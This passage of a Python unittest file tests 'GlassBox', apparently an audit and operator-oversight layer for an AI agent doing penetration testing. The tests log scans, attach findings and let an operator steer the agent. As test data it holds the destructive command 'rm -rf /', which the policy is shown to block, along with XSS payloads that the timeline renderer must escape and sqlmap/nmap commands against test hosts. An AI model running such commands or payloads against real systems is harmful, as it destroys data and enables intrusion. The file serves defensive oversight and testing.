        self.assertEqual(interpret("", "", None), [])


class TestFindingsWiring(unittest.TestCase):
    def test_complete_attaches_findings_from_summary(self):
        with TemporaryDirectory() as d:
            log = Path(d) / "audit.jsonl"
            rec = GlassBoxRecorder(log)
            r = rec.submit("nmap -sV 10.0.0.5", intent="scan")
            rec.complete(r, status="success",
                         result_summary="22/tcp open ssh\n80/tcp open http")
            [loaded] = load_records(log)
            labels = {f["label"] for f in loaded.findings}
            self.assertIn("22/tcp ssh", labels)

    def test_complete_by_tool_use_id_attaches_findings(self):
        with TemporaryDirectory() as d:
            log = Path(d) / "audit.jsonl"
            rec = GlassBoxRecorder(log)
            r = rec.submit("sqlmap -u http://x.test?id=1", tool_use_id="tu_1")
            ok = rec.complete_by_tool_use_id(
                "tu_1", status="success",
                output="Parameter: id\nis vulnerable\nback-end DBMS: MySQL")
            self.assertTrue(ok)
            [loaded] = load_records(log)
            self.assertTrue(any(f["severity"] == "critical" for f in loaded.findings))

    def test_payload_summary_counts_findings(self):
        from glassbox.dashboard import build_payload
        with TemporaryDirectory() as d:
            log = Path(d) / "audit.jsonl"
            rec = GlassBoxRecorder(log)
            r = rec.submit("sqlmap -u http://x.test?id=1")
            rec.complete(r, status="success",
                         result_summary="is vulnerable\nback-end DBMS: MySQL")
            payload = build_payload(log)
            self.assertGreaterEqual(payload["summary"]["findings"], 1)
            self.assertGreaterEqual(payload["summary"]["critical_findings"], 1)

    def test_timeline_escapes_untrusted_findings(self):
        rec = classify("nmap 10.0.0.5")
        rec.findings = [{"type": "vuln", "label": "<img src=x onerror=alert(1)>",
                         "severity": "high", "insight": "<script>evil()</script>"}]
        html = render_timeline([rec])
        self.assertNotIn("<img src=x onerror=alert(1)>", html)
        self.assertNotIn("<script>evil()</script>", html)


class TestMCPShim(unittest.TestCase):
    def _ctx(self, log, *, exec_enabled=False):
        from glassbox.mcp import MCPContext
        return MCPContext(recorder=GlassBoxRecorder(log), exec_enabled=exec_enabled)

    def test_initialize_and_tools_list(self):
        from glassbox.mcp import handle_jsonrpc
        with TemporaryDirectory() as d:
            ctx = self._ctx(Path(d) / "a.jsonl")
            init = handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "initialize"}, ctx)
            self.assertEqual(init["result"]["serverInfo"]["name"], "GlassBox")
            tools = handle_jsonrpc({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}, ctx)
            names = {t["name"] for t in tools["result"]["tools"]}
            self.assertEqual(names, {"run_command", "think", "check_steer"})

    def test_think_then_run_command_records_reasoning(self):
        from glassbox.mcp import handle_jsonrpc
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            ctx = self._ctx(log)
            handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                            "params": {"name": "think",
                                       "arguments": {"text": "map the services first"}}}, ctx)
            resp = handle_jsonrpc({"jsonrpc": "2.0", "id": 2, "method": "tools/call",
                                   "params": {"name": "run_command",
                                              "arguments": {"command": "nmap -sV 10.0.0.5"}}}, ctx)
            self.assertFalse(resp["result"]["isError"])  # simulated success
            [rec] = load_records(log)
            self.assertEqual(rec.reasoning, "map the services first")
            self.assertEqual(rec.session, ctx.session_id)
            self.assertEqual(rec.status, "success")

    def test_destructive_command_is_blocked(self):
        from glassbox.mcp import handle_jsonrpc
        with TemporaryDirectory() as d:
            log = Path(d) / "a.jsonl"
            ctx = self._ctx(log, exec_enabled=True)  # even with exec on, policy blocks
            resp = handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                                   "params": {"name": "run_command",
                                              "arguments": {"command": "rm -rf /"}}}, ctx)
            self.assertTrue(resp["result"]["isError"])
            self.assertIn("BLOCKED", resp["result"]["content"][0]["text"])
            [rec] = load_records(log)
            self.assertEqual(rec.approval, "blocked")

    def test_unknown_tool_errors(self):
        from glassbox.mcp import handle_jsonrpc
        with TemporaryDirectory() as d:
            ctx = self._ctx(Path(d) / "a.jsonl")
            resp = handle_jsonrpc({"jsonrpc": "2.0", "id": 9, "method": "tools/call",
                                   "params": {"name": "nope", "arguments": {}}}, ctx)
            self.assertIn("error", resp)
            self.assertEqual(resp["error"]["code"], -32602)

    def test_notification_returns_none(self):
        from glassbox.mcp import handle_jsonrpc
        with TemporaryDirectory() as d:
            ctx = self._ctx(Path(d) / "a.jsonl")
            self.assertIsNone(handle_jsonrpc(
                {"jsonrpc": "2.0", "method": "notifications/initialized"}, ctx))

    def test_check_steer_returns_and_clears(self):
        from glassbox.mcp import handle_jsonrpc
        with TemporaryDirectory() as d:
            ctx = self._ctx(Path(d) / "a.jsonl")
            ctx.add_steer("focus on /admin")
            self.assertEqual(ctx.steer_depth(), 1)
            resp = handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                                   "params": {"name": "check_steer", "arguments": {}}}, ctx)
            self.assertIn("/admin", resp["result"]["content"][0]["text"])
            self.assertEqual(ctx.steer_depth(), 0)  # drained

    def test_run_command_surfaces_pending_steer(self):
        from glassbox.mcp import handle_jsonrpc
        with TemporaryDirectory() as d:
            ctx = self._ctx(Path(d) / "a.jsonl")
            ctx.add_steer("skip to exploitation")
            resp = handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                                   "params": {"name": "run_command",
                                              "arguments": {"command": "nmap 10.0.0.5"}}}, ctx)
            self.assertIn("operator steering", resp["result"]["content"][0]["text"])
            self.assertIn("skip to exploitation", resp["result"]["content"][0]["text"])
            self.assertEqual(ctx.steer_depth(), 0)  # consumed by the command


if __name__ == "__main__":
    unittest.main()
